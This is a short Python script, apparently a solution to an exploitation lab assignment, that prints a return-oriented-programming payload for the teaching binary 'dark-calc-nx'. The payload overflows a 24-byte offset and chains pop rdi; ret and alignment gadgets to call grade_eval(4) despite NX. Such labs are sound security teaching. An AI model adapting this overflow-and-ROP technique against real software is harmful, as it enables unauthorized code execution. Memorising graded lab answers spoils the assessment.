#!/usr/bin/env python3
"""Task 3: use ROP to call grade_eval(4) in attack/dark-calc-nx."""
import sys
import struct

ret = 0x401a34          # ret 指令（c3）
pop_rdi_ret = 0x401a33  # 从 0x401a33 开始解码：5f c3 = pop rdi; ret
grade_eval = 0x401978   # nm 里的 grade_eval
main = 0x4019b4         # nm 里的 main

payload  = b"A" * 24                          # 填充到 input 返回地址（偏移 24）
payload += struct.pack("<Q", ret)              # 栈对齐，给 grade_eval 里的 printf 用
payload += struct.pack("<Q", pop_rdi_ret)      # pop rdi; ret
payload += struct.pack("<Q", 4)                # edi = 4
payload += struct.pack("<Q", grade_eval)       # 调用 grade_eval(4)
payload += struct.pack("<Q", ret)              # grade_eval 返回后的对齐
payload += struct.pack("<Q", main)             # 回到 main，EOF 时干净退出

sys.stdout.buffer.write(payload)